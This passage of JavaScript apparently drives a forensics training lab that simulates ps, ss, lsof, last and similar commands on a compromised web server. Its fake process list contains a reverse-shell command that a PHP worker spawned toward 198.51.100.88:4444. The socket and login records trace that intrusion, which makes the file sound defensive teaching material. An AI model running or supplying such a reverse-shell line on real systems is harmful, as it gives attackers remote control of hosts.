(function () {
  var BOOT = 'Feb09';
  var P = [
    ['root', 1, 0, '0.0', '0.3', 167900, 13180, '?', 'Ss', BOOT, '1:12', '/sbin/init', 'Tue Feb  9 12:18:31 2027'],
    ['root', 2, 0, '0.0', '0.0', 0, 0, '?', 'S', BOOT, '0:00', '[kthreadd]', 'Tue Feb  9 12:18:31 2027'],
    ['root', 3, 2, '0.0', '0.0', 0, 0, '?', 'I<', BOOT, '0:00', '[rcu_gp]', 'Tue Feb  9 12:18:31 2027'],
    ['root', 4, 2, '0.0', '0.0', 0, 0, '?', 'I<', BOOT, '0:00', '[rcu_par_gp]', 'Tue Feb  9 12:18:31 2027'],
    ['root', 11, 2, '0.0', '0.0', 0, 0, '?', 'S', BOOT, '0:21', '[ksoftirqd/0]', 'Tue Feb  9 12:18:31 2027'],
    ['root', 12, 2, '0.0', '0.0', 0, 0, '?', 'I', BOOT, '1:40', '[rcu_sched]', 'Tue Feb  9 12:18:31 2027'],
    ['root', 13, 2, '0.0', '0.0', 0, 0, '?', 'S', BOOT, '0:03', '[migration/0]', 'Tue Feb  9 12:18:31 2027'],
    ['root', 389, 1, '0.0', '0.6', 64956, 25812, '?', 'S<s', BOOT, '0:44', '/lib/systemd/systemd-journald', 'Tue Feb  9 12:18:34 2027'],
    ['root', 421, 1, '0.0', '0.1', 25496, 6316, '?', 'Ss', BOOT, '0:02', '/lib/systemd/systemd-udevd', 'Tue Feb  9 12:18:34 2027'],
    ['root', 552, 1, '0.0', '0.6', 289316, 27304, '?', 'SLsl', BOOT, '0:57', '/sbin/multipathd -d -s', 'Tue Feb  9 12:18:35 2027'],
    ['systemd+', 610, 1, '0.0', '0.1', 89360, 6560, '?', 'Ssl', BOOT, '0:06', '/lib/systemd/systemd-timesyncd', 'Tue Feb  9 12:18:36 2027'],
    ['systemd+', 640, 1, '0.0', '0.2', 16120, 8028, '?', 'Ss', BOOT, '0:03', '/lib/systemd/systemd-networkd', 'Tue Feb  9 12:18:36 2027'],
    ['systemd+', 642, 1, '0.0', '0.3', 25528, 12572, '?', 'Ss', BOOT, '0:05', '/lib/systemd/systemd-resolved', 'Tue Feb  9 12:18:36 2027'],
    ['root', 780, 1, '0.0', '0.0', 86932, 2520, '?', 'S<sl', BOOT, '0:09', '/sbin/auditd', 'Tue Feb  9 12:18:37 2027'],
    ['message+', 809, 1, '0.0', '0.1', 8932, 4824, '?', 'Ss', BOOT, '0:05', '@dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only', 'Tue Feb  9 12:18:37 2027'],
    ['root', 811, 1, '0.0', '0.0', 6896, 2944, '?', 'Ss', BOOT, '0:04', '/usr/sbin/cron -f -P', 'Tue Feb  9 12:18:37 2027'],
    ['root', 812, 1, '0.0', '0.1', 15236, 7464, '?', 'Ss', BOOT, '0:03', '/lib/systemd/systemd-logind', 'Tue Feb  9 12:18:37 2027'],
    ['root', 813, 1, '0.0', '0.4', 32616, 18920, '?', 'Ss', BOOT, '0:00', '/usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers', 'Tue Feb  9 12:18:37 2027'],
    ['syslog', 815, 1, '0.0', '0.1', 222400, 5360, '?', 'Ssl', BOOT, '0:11', '/usr/sbin/rsyslogd -n -iNONE', 'Tue Feb  9 12:18:37 2027'],
    ['root', 901, 1, '0.0', '0.2', 15432, 9112, '?', 'Ss', BOOT, '0:31', 'sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups', 'Tue Feb  9 12:18:38 2027'],
    ['root', 1102, 1, '0.0', '0.0', 155772, 3376, '?', 'Sl', BOOT, '0:10', '/var/ossec/bin/wazuh-execd', 'Tue Feb  9 12:18:40 2027'],
    ['wazuh', 1121, 1, '0.0', '0.1', 304524, 5552, '?', 'Sl', BOOT, '1:52', '/var/ossec/bin/wazuh-agentd', 'Tue Feb  9 12:18:41 2027'],
    ['root', 1135, 1, '0.0', '0.3', 453332, 12376, '?', 'SNl', BOOT, '3:05', '/var/ossec/bin/wazuh-syscheckd', 'Tue Feb  9 12:18:41 2027'],
    ['root', 1150, 1, '0.0', '0.1', 677164, 6088, '?', 'Sl', BOOT, '1:21', '/var/ossec/bin/wazuh-logcollector', 'Tue Feb  9 12:18:42 2027'],
    ['root', 1168, 1, '0.0', '0.6', 1007604, 25880, '?', 'Sl', BOOT, '0:58', '/var/ossec/bin/wazuh-modulesd', 'Tue Feb  9 12:18:42 2027'],
    ['root', 1210, 1, '0.0', '0.0', 55272, 1680, '?', 'Ss', BOOT, '0:00', 'nginx: master process /usr/sbin/nginx -g daemon on; master_process on;', 'Tue Feb  9 12:18:43 2027'],
    ['www-data', 1211, 1210, '0.0', '0.1', 56104, 6420, '?', 'S', BOOT, '2:14', 'nginx: worker process', 'Tue Feb  9 12:18:43 2027'],
    ['mysql', 1388, 1, '0.1', '9.8', 1792420, 395812, '?', 'Ssl', BOOT, '21:40', '/usr/sbin/mysqld', 'Tue Feb  9 12:18:44 2027'],
    ['root', 1702, 1, '0.0', '0.4', 210844, 18040, '?', 'Ss', BOOT, '0:52', 'php-fpm: master process (/etc/php/8.1/fpm/php-fpm.conf)', 'Tue Feb  9 12:18:45 2027'],
    ['www-data', 1844, 1702, '0.0', '0.9', 215720, 38212, '?', 'S', BOOT, '1:13', 'php-fpm: pool www', 'Tue Feb  9 12:18:45 2027'],
    ['www-data', 1845, 1702, '0.0', '0.9', 215720, 37988, '?', 'S', BOOT, '1:09', 'php-fpm: pool www', 'Tue Feb  9 12:18:45 2027'],
    ['www-data', 41438, 1844, '0.0', '0.0', 2892, 980, '?', 'S', 'Feb23', '0:00', "sh -c bash -c 'bash -i >& /dev/tcp/198.51.100.88/4444 0>&1'", 'Tue Feb 23 14:18:56 2027'],
    ['www-data', 41439, 41438, '0.0', '0.1', 8784, 5300, '?', 'S', 'Feb23', '0:00', 'bash -i', 'Tue Feb 23 14:18:56 2027'],
    ['root', 42290, 1, '0.0', '0.1', 9284, 4412, 'tty1', 'Ss', '14:28', '0:00', '/bin/login -p --', 'Wed Feb 24 14:28:02 2027'],
    ['analyst', 42301, 42290, '0.0', '0.1', 8792, 5408, 'tty1', 'S', '14:28', '0:00', '-bash', 'Wed Feb 24 14:28:09 2027'],
    ['analyst', 42388, 42301, '0.0', '0.0', 10072, 3364, 'tty1', 'R+', '14:30', '0:00', 'ps', 'Wed Feb 24 14:30:00 2027']
  ];
  var byPid = {};
  P.forEach(function (p) { byPid[p[1]] = p; });
  function pad(s, n) { s = String(s); while (s.length < n) s += ' '; return s; }
  function padl(s, n) { s = String(s); while (s.length < n) s = ' ' + s; return s; }
  function cmdOf(p, argv) { return p[1] === 42388 ? 'ps ' + argv : p[11]; }
  function treeRows() {
    var rows = [], kids = {};
    P.forEach(function (p) { if (p[1] > 2) (kids[p[2]] = kids[p[2]] || []).push(p); });
    rows.push({ p: byPid[2], pre: '' });
    P.forEach(function (p) { if (p[2] === 2) rows.push({ p: p, pre: ' \\_ ' }); });
    function walk(p, depthPre, last) {
      var ks = kids[p[1]] || [];
      ks.forEach(function (k, i) {
        rows.push({ p: k, pre: depthPre + ' \\_ ' });
        walk(k, depthPre + (i < ks.length - 1 && (kids[k[1]] || []).length ? ' |  ' : '    '), i === ks.length - 1);
      });
    }
    rows.push({ p: byPid[1], pre: '' });
    (kids[1] || []).forEach(function (k) { rows.push({ p: k, pre: '' }); walk(k, '', true); });
    return rows;
  }
  function aux(rows, argv) {
    var out = ['USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND'];
    rows.forEach(function (r) {
      var p = r.p || r;
      out.push(pad(p[0], 8) + ' ' + padl(p[1], 7) + ' ' + padl(p[3], 4) + ' ' + padl(p[4], 4) + ' ' + padl(p[5], 6) + ' ' + padl(p[6], 5) + ' ' + pad(p[7], 8) + ' ' + pad(p[8], 4) + ' ' + pad(p[9], 5) + padl(p[10], 7) + ' ' + (r.pre || '') + cmdOf(p, argv));
    });
    return out;
  }
  function ef(rows, argv) {
    var out = ['UID          PID    PPID  C STIME TTY          TIME CMD'];
    rows.forEach(function (r) {
      var p = r.p || r, t = p[10].split(':'), tm = '00:' + (t[0].length < 2 ? '0' + t[0] : t[0]) + ':' + t[1];
      out.push(pad(p[0], 8) + padl(p[1], 8) + padl(p[2], 8) + '  0 ' + pad(p[9], 5) + ' ' + pad(p[7], 8) + ' ' + tm + ' ' + (r.pre || '') + cmdOf(p, argv));
    });
    return out;
  }
  function psFn(args, ctx) {
    var a = args.join(' ').trim();
    var all = P.map(function (p) { return { p: p }; });
    if (/^(aux|-aux|axu|auxww|aux ww|-ax u|ax)$/.test(a)) return aux(all, a).join('\n');
    if (/^(auxf|axfu|auxwf|auxfww|faux|-ef --forest|--forest -ef|-ejH|axjf)$/.test(a)) return (/ef|ejH/.test(a) ? ef(treeRows(), a) : aux(treeRows(), a)).join('\n');
    if (/^(-ef|-e -f|-aef|-eF)$/.test(a)) return ef(all, a).join('\n');
    var m = /^-(?:e|A)?o ?(\S+)(?:\s+--sort[= ]\S+)?$/.exec(a) || /^-e -o (\S+)$/.exec(a) || /^-eo (\S+)$/.exec(a);
    if (m) {
      var cols = m[1].split(',');
      var H = { pid: ['PID', 7, 1], ppid: ['PPID', 7, 1], user: ['USER', 8, 0], lstart: ['STARTED', 24, 0], cmd: ['CMD', 0, 0], args: ['COMMAND', 0, 0], comm: ['COMMAND', 15, 0], stat: ['STAT', 4, 0], tty: ['TT', 8, 0], start: ['START', 5, 0], time: ['TIME', 8, 1], uid: ['UID', 5, 1], etime: ['ELAPSED', 11, 1] };
      var bad = cols.filter(function (c) { return !H[c]; });
      if (bad.length) return { err: 'error: unknown user-defined format specifier "' + bad[0] + '"\nKestrel Terminal supports: pid,ppid,user,uid,lstart,stat,tty,start,time,comm,cmd,args', code: 1 };
      var out = [cols.map(function (c) { var h = H[c]; return h[2] ? padl(h[0], h[1]) : h[1] ? pad(h[0], h[1]) : h[0]; }).join(' ')];
      P.forEach(function (p) {
        out.push(cols.map(function (c) {
          var h = H[c], v = { pid: p[1], ppid: p[2], user: p[0], uid: { root: 0, 'www-data': 33, analyst: 1000, syslog: 107, mysql: 113, wazuh: 114, 'systemd+': 101, 'message+': 103 }[p[0]], lstart: p[12], cmd: cmdOf(p, a), args: cmdOf(p, a), comm: (cmdOf(p, a).replace(/^\[|\]$/g, '').split(' ')[0].split('/').pop()).slice(0, 15), stat: p[8], tty: p[7], start: p[9], time: '00:0' + p[10], etime: '-' }[c];
          return h[2] ? padl(v, h[1]) : h[1] ? pad(v, h[1]) : v;
        }).join(' '));
      });
      return out.join('\n');
    }
    var pm = /^-(?:f)?p ?([\d,]+)$/.exec(a) || /^-p ([\d,]+) -f$/.exec(a) || /^-fp ([\d,]+)$/.exec(a);
    if (pm) {
      var sel = pm[1].split(',').map(Number).filter(function (x) { return byPid[x]; }).map(function (x) { return { p: byPid[x] }; });
      if (!sel.length) return { out: /f/.test(a) ? 'UID          PID    PPID  C STIME TTY          TIME CMD' : '    PID TTY          TIME CMD', code: 1 };
      return (/f/.test(a) ? ef(sel, a) : ['    PID TTY          TIME CMD'].concat(sel.map(function (r) { return padl(r.p[1], 7) + ' ' + pad(r.p[7], 8) + ' 00:00:00 ' + cmdOf(r.p, a).split(' ')[0].replace(/^.*\//, '').slice(0, 15); }))).join('\n');
    }
    var um = /^-u ?(\S+)(?: -f)?$/.exec(a) || /^-fu ?(\S+)$/.exec(a);
    if (um) {
      var us = P.filter(function (p) { return p[0] === um[1]; }).map(function (p) { return { p: p }; });
      return (/f/.test(a) ? ef(us, a) : ['    PID TTY          TIME CMD'].concat(us.map(function (r) { return padl(r.p[1], 7) + ' ' + pad(r.p[7], 8) + ' 00:00:00 ' + cmdOf(r.p, a).split(' ')[0].replace(/^.*\//, '').slice(0, 15); }))).join('\n');
    }
    if (!a) return '    PID TTY          TIME CMD\n  42301 tty1     00:00:00 bash\n  42388 tty1     00:00:00 ps';
    return { err: 'ps: that option is not available in this lab.\nTry: ps aux   ps auxf   ps -ef   ps -ef --forest   ps -eo pid,ppid,user,lstart,cmd   ps -fp 41439   ps -u www-data', code: 1 };
  }

  var LISTEN = [
    ['udp', 'UNCONN', '0', '0', '127.0.0.53%lo:53', '0.0.0.0:*', 'users:(("systemd-resolve",pid=642,fd=13))'],
    ['tcp', 'LISTEN', '0', '4096', '127.0.0.53%lo:53', '0.0.0.0:*', 'users:(("systemd-resolve",pid=642,fd=14))'],
    ['tcp', 'LISTEN', '0', '128', '0.0.0.0:22', '0.0.0.0:*', 'users:(("sshd",pid=901,fd=3))'],
    ['tcp', 'LISTEN', '0', '511', '0.0.0.0:80', '0.0.0.0:*', 'users:(("nginx",pid=1211,fd=6),("nginx",pid=1210,fd=6))'],
    ['tcp', 'LISTEN', '0', '511', '0.0.0.0:443', '0.0.0.0:*', 'users:(("nginx",pid=1211,fd=8),("nginx",pid=1210,fd=8))'],
    ['tcp', 'LISTEN', '0', '151', '127.0.0.1:3306', '0.0.0.0:*', 'users:(("mysqld",pid=1388,fd=23))'],
    ['tcp', 'LISTEN', '0', '70', '127.0.0.1:33060', '0.0.0.0:*', 'users:(("mysqld",pid=1388,fd=21))'],
    ['tcp', 'LISTEN', '0', '128', '[::]:22', '[::]:*', 'users:(("sshd",pid=901,fd=4))']
  ];
  var ESTAB = [
    ['tcp', 'ESTAB', '0', '0', '172.16.10.10:41522', '198.51.100.88:4444', 'users:(("bash",pid=41439,fd=2),("bash",pid=41439,fd=1),("bash",pid=41439,fd=0))'],
    ['tcp', 'ESTAB', '0', '0', '172.16.10.10:443', '192.0.2.140:51877', 'users:(("nginx",pid=1211,fd=14))'],
    ['tcp', 'ESTAB', '0', '0', '127.0.0.1:3306', '127.0.0.1:50214', 'users:(("mysqld",pid=1388,fd=38))'],
    ['tcp', 'ESTAB', '0', '0', '127.0.0.1:50214', '127.0.0.1:3306', 'users:(("php-fpm8.1",pid=1845,fd=11))']
  ];
  function ssFn(args, ctx) {
    var flags = args.join('').replace(/-/g, ''), bad = flags.replace(/[tulnpae4r]/g, '');
    if (bad) return { err: "ss: that option is not available in this lab.\nTry: ss -tulpn (listening sockets), ss -tnp (established TCP), ss -antp (all TCP)", code: 1 };
    var t = /t/.test(flags), u = /u/.test(flags), l = /l/.test(flags), a = /a/.test(flags), p = /p/.test(flags);
    if (!t && !u) { t = true; }
    var rows = [];
    if (l || a) LISTEN.forEach(function (r) { if ((r[0] === 'tcp' && t) || (r[0] === 'udp' && u)) rows.push(r); });
    if (!l || a) ESTAB.forEach(function (r) { if (t) rows.push(r); });
    var both = t && u;
    var head = (both ? 'Netid ' : '') + 'State  Recv-Q Send-Q       Local Address:Port     Peer Address:Port Process';
    return [head].concat(rows.map(function (r) {
      var proc = p ? (ctx.isRoot || /analyst/.test(r[6]) ? r[6] : '') : '';
      return (both ? pad(r[0], 6) : '') + pad(r[1], 7) + pad(r[2], 7) + pad(r[3], 6) + padl(r[4], 25) + ' ' + pad(r[5], 22) + proc;
    })).join('\n') + (p && !ctx.isRoot ? '\n' : '');
  }
  function netstatFn(args, ctx) {
    var flags = args.join('').replace(/-/g, ''), bad = flags.replace(/[tulnpae]/g, '');
    if (bad) return { err: 'netstat: that option is not available in this lab.\nTry: netstat -tulpn, netstat -antp', code: 1 };
    var l = /l/.test(flags), a = /a/.test(flags), p = /p/.test(flags), u = /u/.test(flags), t = /t/.test(flags) || !u;
    var rows = [];
    function prog(r) { var m = /"([^"]+)",pid=(\d+)/.exec(r[6]); return m ? m[2] + '/' + m[1] : '-'; }
    if (l || a) LISTEN.forEach(function (r) { if ((r[0] === 'tcp' && t) || (r[0] === 'udp' && u)) rows.push([r[0] + (/\[/.test(r[4]) ? '6' : ''), r[2], r[3] === '4096' || r[3] === '128' || r[3] === '511' || r[3] === '151' || r[3] === '70' ? '0' : r[3], r[4].replace('%lo', '').replace('[::]', ':::').replace(/:(\d+)$/, ':$1'), r[5].replace('[::]:*', ':::*'), r[0] === 'udp' ? '' : 'LISTEN', prog(r)]); });
    if (!l || a) ESTAB.forEach(function (r) { if (t) rows.push(['tcp', '0', '0', r[4], r[5], 'ESTABLISHED', prog(r)]); });
    var out = ['Active Internet connections ' + (l ? '(only servers)' : a ? '(servers and established)' : '(w/o servers)'), 'Proto Recv-Q Send-Q Local Address           Foreign Address         State       ' + (p ? 'PID/Program name' : '')];
    rows.forEach(function (r) { out.push(pad(r[0], 6) + padl(r[1], 6) + padl(r[2], 7) + ' ' + pad(r[3], 23) + ' ' + pad(r[4], 23) + ' ' + pad(r[5], 11) + ' ' + (p ? (ctx.isRoot ? r[6] : '-') : '')); });
    return out.join('\n');
  }

  var LSOF = {
    '41439': ['COMMAND   PID     USER   FD   TYPE DEVICE SIZE/OFF    NODE NAME', 'bash    41439 www-data  cwd    DIR  252,1     4096  263004 /var/www/html/assets/img', 'bash    41439 www-data  rtd    DIR  252,1     4096       2 /', 'bash    41439 www-data  txt    REG  252,1  1396520 1311075 /usr/bin/bash', 'bash    41439 www-data  mem    REG  252,1  2220400 1316592 /usr/lib/x86_64-linux-gnu/libc.so.6', 'bash    41439 www-data  mem    REG  252,1   200136 1316614 /usr/lib/x86_64-linux-gnu/libtinfo.so.6.3', 'bash    41439 www-data  mem    REG  252,1   240936 1316572 /usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2', 'bash    41439 www-data    0u  IPv4 812233      0t0     TCP 172.16.10.10:41522->198.51.100.88:4444 (ESTABLISHED)', 'bash    41439 www-data    1u  IPv4 812233      0t0     TCP 172.16.10.10:41522->198.51.100.88:4444 (ESTABLISHED)', 'bash    41439 www-data    2u  IPv4 812233      0t0     TCP 172.16.10.10:41522->198.51.100.88:4444 (ESTABLISHED)', 'bash    41439 www-data  255u  IPv4 812233      0t0     TCP 172.16.10.10:41522->198.51.100.88:4444 (ESTABLISHED)'],
    '41438': ['COMMAND   PID     USER   FD   TYPE DEVICE SIZE/OFF    NODE NAME', 'sh      41438 www-data  cwd    DIR  252,1     4096  263004 /var/www/html/assets/img', 'sh      41438 www-data  rtd    DIR  252,1     4096       2 /', 'sh      41438 www-data  txt    REG  252,1   125688 1310774 /usr/bin/dash', 'sh      41438 www-data    0r  FIFO   0,13      0t0  811902 pipe', 'sh      41438 www-data    1w  FIFO   0,13      0t0  811903 pipe', 'sh      41438 www-data    2w  FIFO   0,13      0t0  811903 pipe']
  };
  function lsofFn(args, ctx) {
    var a = args.join(' ').trim();
    var pm = /^-p ?(\d+)$/.exec(a);
    if (pm) {
      if (!LSOF[pm[1]]) return { out: '', code: 1 };
      if (!ctx.isRoot) return { out: LSOF[pm[1]].slice(0, 1).concat(LSOF[pm[1]].slice(1, 3).map(function (l) { return l.replace(/\s+\S+\s+\S+\s+\S+\s+\S+\s+(\S+)$/, '    unknown                                $1 (readlink: Permission denied)'); })).join('\n'), code: 1 };
      return LSOF[pm[1]].join('\n');
    }
    if (/^-i( ?:?\S*)?(\s+-n|\s+-P|\s+-nP|\s+-Pn)*$/.test(a) || /^-n?P?i/.test(a.replace(/-([nP]+)i/, '-i'))) {
      if (!ctx.isRoot) return { out: '', code: 1 };
      var rows = ['COMMAND     PID     USER   FD   TYPE  DEVICE SIZE/OFF NODE NAME', 'systemd-r   642 systemd-resolve   13u  IPv4   18342      0t0  UDP localhost:domain', 'systemd-r   642 systemd-resolve   14u  IPv4   18343      0t0  TCP localhost:domain (LISTEN)', 'sshd        901     root    3u  IPv4   19801      0t0  TCP *:ssh (LISTEN)', 'sshd        901     root    4u  IPv6   19803      0t0  TCP *:ssh (LISTEN)', 'nginx      1210     root    6u  IPv4   20412      0t0  TCP *:http (LISTEN)', 'nginx      1210     root    8u  IPv4   20414      0t0  TCP *:https (LISTEN)', 'nginx      1211 www-data    6u  IPv4   20412      0t0  TCP *:http (LISTEN)', 'nginx      1211 www-data    8u  IPv4   20414      0t0  TCP *:https (LISTEN)', 'nginx      1211 www-data   14u  IPv4  830021      0t0  TCP 172.16.10.10:https->192.0.2.140:51877 (ESTABLISHED)', 'mysqld     1388    mysql   21u  IPv4   21208      0t0  TCP localhost:33060 (LISTEN)', 'mysqld     1388    mysql   23u  IPv4   21210      0t0  TCP localhost:mysql (LISTEN)', 'bash      41439 www-data    0u  IPv4  812233      0t0  TCP 172.16.10.10:41522->198.51.100.88:4444 (ESTABLISHED)', 'bash      41439 www-data    1u  IPv4  812233      0t0  TCP 172.16.10.10:41522->198.51.100.88:4444 (ESTABLISHED)', 'bash      41439 www-data    2u  IPv4  812233      0t0  TCP 172.16.10.10:41522->198.51.100.88:4444 (ESTABLISHED)'];
      var f = /:(\d+)/.exec(a);
      if (f) rows = rows.slice(0, 1).concat(rows.slice(1).filter(function (l) { return l.indexOf(':' + f[1]) >= 0 || (f[1] === '22' && /:ssh/.test(l)) || (f[1] === '443' && /:https/.test(l)) || (f[1] === '80' && /:http /.test(l)); }));
      if (/-n|-P|nP|Pn/.test(a)) rows = rows.map(function (l) { return l.replace(/localhost/g, '127.0.0.1').replace(':https', ':443').replace(':http ', ':80 ').replace(':ssh', ':22').replace(':domain', ':53').replace(':mysql', ':3306'); });
      return rows.length > 1 ? rows.join('\n') : { out: '', code: 1 };
    }
    return { err: 'lsof: that option is not available in this lab.\nTry: lsof -p 41439   lsof -i   lsof -i :4444', code: 1 };
  }

  var WTMP = [
    ['analyst', 'tty1', '', 'Wed Feb 24 14:28', '  still logged in'],
    ['sysops', 'pts/0', '198.51.100.88', 'Wed Feb 24 02:11', ' - 02:39  (00:27)'],
    ['svc_deploy', 'pts/0', '203.0.113.53', 'Tue Feb 23 03:47', ' - 04:21  (00:33)'],
    ['svc_deploy', 'pts/0', '10.10.40.22', 'Mon Feb 22 16:30', ' - 16:41  (00:11)'],
    ['jsmith', 'pts/0', '10.10.40.12', 'Mon Feb 22 15:02', ' - 15:20  (00:18)'],
    ['jsmith', 'pts/0', '10.10.40.12', 'Thu Feb 18 09:41', ' - 10:02  (00:20)'],
    ['svc_deploy', 'pts/0', '10.10.40.22', 'Mon Feb 15 16:30', ' - 16:39  (00:09)'],
    ['jsmith', 'pts/0', '10.10.40.12', 'Wed Feb 10 10:12', ' - 10:31  (00:19)'],
    ['reboot', 'system boot', '5.15.0-131-generic', 'Tue Feb  9 12:18', '   still running'],
    ['jsmith', 'pts/0', '10.10.40.12', 'Tue Feb  9 12:02', ' - down   (00:15)']
  ];
  function lastFn(args, ctx) {
    var n = null, wide = false, user = null, i = 0;
    for (; i < args.length; i++) {
      var a = args[i], m;
      if (a === '-n') { n = +args[++i]; continue; }
      if ((m = /^-n?(\d+)$/.exec(a))) { n = +m[1]; continue; }
      if (a === '-w') { wide = true; continue; }
      if (a === '-a' || a === '-i' || a === '-F' || a === '-x') continue;
      if (a[0] === '-') return { err: "last: that option is not available in this lab.\nTry: last, last -n 5, last -w, last USERNAME", code: 1 };
      user = a;
    }
    var rows = WTMP.filter(function (r) { return !user || r[0] === user || (user === 'reboot' && r[0] === 'reboot'); });
    if (n != null) rows = rows.slice(0, n);
    var w = wide ? Math.max(8, Math.max.apply(null, rows.map(function (r) { return r[0].length; }))) : 8;
    var out = rows.map(function (r) { return pad(r[0].slice(0, w), w) + ' ' + pad(r[1], 12) + ' ' + pad(r[2].slice(0, 16), 16) + ' ' + r[3] + r[4]; });
    out.push('', 'wtmp begins Mon Feb  1 00:00:04 2027');
    return out.join('\n');
  }
  function lastbFn(args, ctx) {
    if (!ctx.isRoot) return { err: 'lastb: /var/log/btmp: Permission denied', code: 1 };
    var n = null, wide = false, user = null;
    for (var i = 0; i < args.length; i++) { var a = args[i], m; if (a === '-n') { n = +args[++i]; continue; } if ((m = /^-n?(\d+)$/.exec(a))) { n = +m[1]; continue; } if (a === '-w') { wide = true; continue; } if (a === '-i' || a === '-a') continue; if (a[0] === '-') return { err: 'lastb: that option is not available in this lab. Try: lastb -n 20, lastb -w, lastb USERNAME', code: 1 }; user = a; }
    var t = ctx.readRaw('/var/log/auth.log') || '', rows = [];
    t.split('\n').forEach(function (l) {
      var mm = /^(\w{3}) +(\d+) (\d\d:\d\d):\d\d \S+ sshd\[\d+\]: Failed password for (?:invalid user )?(\S+) from (\S+) port/.exec(l);
      if (mm && (!user || mm[4] === user)) rows.push([mm[4], 'ssh:notty', mm[5], mm[1] + ' ' + (mm[2].length < 2 ? ' ' + mm[2] : mm[2]), mm[3]]);
    });
    rows.reverse();
    if (n != null) rows = rows.slice(0, n);
    var day = function (md) { var d = new Date(Date.UTC(2027, { Jan: 0, Feb: 1, Mar: 2 }[md.slice(0, 3)], +md.slice(4))); return ['Sun', 'Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat'][d.getUTCDay()]; };
    var w = wide ? Math.max(8, Math.max.apply(null, [8].concat(rows.map(function (r) { return r[0].length; })))) : 8;
    var out = rows.map(function (r) { return pad(r[0].slice(0, w), w) + ' ' + pad(r[1], 12) + ' ' + pad(r[2], 16) + ' ' + day(r[3]) + ' ' + r[3] + ' ' + r[4] + ' - ' + r[4] + '  (00:00)'; });
    out.push('', 'btmp begins Mon Feb  1 00:00:04 2027');
    return { out: out.join('\n'), delay: 300 };
  }
  var LASTLOG = [['root', '', '', '**Never logged in**'], ['daemon', '', '', '**Never logged in**'], ['bin', '', '', '**Never logged in**'], ['sys', '', '', '**Never logged in**'], ['sync', '', '', '**Never logged in**'], ['games', '', '', '**Never logged in**'], ['man', '', '', '**Never logged in**'], ['lp', '', '', '**Never logged in**'], ['mail', '', '', '**Never logged in**'], ['news', '', '', '**Never logged in**'], ['uucp', '', '', '**Never logged in**'], ['proxy', '', '', '**Never logged in**'], ['www-data', '', '', '**Never logged in**'], ['backup', '', '', '**Never logged in**'], ['list', '', '', '**Never logged in**'], ['irc', '', '', '**Never logged in**'], ['gnats', '', '', '**Never logged in**'], ['nobody', '', '', '**Never logged in**'], ['_apt', '', '', '**Never logged in**'], ['systemd-network', '', '', '**Never logged in**'], ['systemd-resolve', '', '', '**Never logged in**'], ['messagebus', '', '', '**Never logged in**'], ['systemd-timesync', '', '', '**Never logged in**'], ['pollinate', '', '', '**Never logged in**'], ['sshd', '', '', '**Never logged in**'], ['syslog', '', '', '**Never logged in**'], ['uuidd', '', '', '**Never logged in**'], ['tcpdump', '', '', '**Never logged in**'], ['tss', '', '', '**Never logged in**'], ['landscape', '', '', '**Never logged in**'], ['usbmux', '', '', '**Never logged in**'], ['mysql', '', '', '**Never logged in**'], ['wazuh', '', '', '**Never logged in**'], ['lxd', '', '', '**Never logged in**'], ['analyst', 'tty1', '', 'Wed Feb 24 14:28:09 +0000 2027'], ['jsmith', 'pts/0', '10.10.40.12', 'Mon Feb 22 15:02:31 +0000 2027'], ['svc_deploy', 'pts/0', '203.0.113.53', 'Tue Feb 23 03:47:12 +0000 2027'], ['sysops', 'pts/0', '198.51.100.88', 'Wed Feb 24 02:11:40 +0000 2027']];
  function lastlogFn(args) {
    var user = null;
    if (args[0] === '-u') user = args[1];
    else if (args.length) return { err: 'lastlog: that option is not available in this lab. Try: lastlog, lastlog -u USER', code: 1 };
    var rows = LASTLOG.filter(function (r) { return !user || r[0] === user; });
    if (user && !rows.length) return { err: 'lastlog: Unknown user or range: ' + user, code: 1 };
    return ['Username         Port     From             Latest'].concat(rows.map(function (r) { return pad(r[0], 16) + ' ' + pad(r[1], 8) + ' ' + pad(r[2], 16) + ' ' + r[3]; })).join('\n');
  }
  function crontabFn(args, ctx) {
    var a = args.join(' ');
    if (/(^|\s)-[er]/.test(a)) return { err: 'crontab: editing is disabled; this host is evidence. Record changes in the ticket instead.', code: 1 };
    var um = /-u (\S+)/.exec(a);
    if (um && !ctx.isRoot) return { err: 'crontab: must be privileged to use -u', code: 1 };
    if (!/-l/.test(a)) return { err: 'usage:\tcrontab [-u user] file\n\tcrontab [ -u user ] [ -i ] { -e | -l | -r }\n\t\t(default operation is replace, per 1003.2)\n\t-l\t(list user\'s crontab)', code: 1 };
    return { err: 'no crontab for ' + (um ? um[1] : ctx.user.name), code: 1 };
  }

  var TIMERS = ['NEXT                        LEFT          LAST                        PASSED       UNIT                         ACTIVATES',
    'Wed 2027-02-24 14:39:00 UTC 8min left     Wed 2027-02-24 14:09:01 UTC 21min ago    phpsessionclean.timer        phpsessionclean.service',
    'Wed 2027-02-24 18:51:12 UTC 4h 21min left Wed 2027-02-24 06:22:40 UTC 8h ago       motd-news.timer              motd-news.service',
    'Wed 2027-02-24 20:02:55 UTC 5h 32min left Wed 2027-02-24 08:47:13 UTC 5h 43min ago apt-daily.timer              apt-daily.service',
    'Thu 2027-02-25 00:00:00 UTC 9h left       Wed 2027-02-24 00:00:00 UTC 14h ago      dpkg-db-backup.timer         dpkg-db-backup.service',
    'Thu 2027-02-25 00:00:00 UTC 9h left       Wed 2027-02-24 00:00:00 UTC 14h ago      logrotate.timer              logrotate.service',
    'Thu 2027-02-25 06:13:30 UTC 15h left      Wed 2027-02-24 06:41:02 UTC 7h ago       apt-daily-upgrade.timer      apt-daily-upgrade.service',
    'Thu 2027-02-25 12:33:44 UTC 22h left      Wed 2027-02-24 12:33:44 UTC 1h 56min ago systemd-tmpfiles-clean.timer systemd-tmpfiles-clean.service',
    'Sun 2027-02-28 03:10:51 UTC 3 days left   Sun 2027-02-21 03:10:16 UTC 3 days ago   e2scrub_all.timer            e2scrub_all.service',
    'Mon 2027-03-01 00:34:49 UTC 4 days left   Mon 2027-02-22 00:51:30 UTC 2 days ago   fstrim.timer                 fstrim.service',
    '', '9 timers listed.', 'Pass --all to see loaded but inactive timers, too.'];
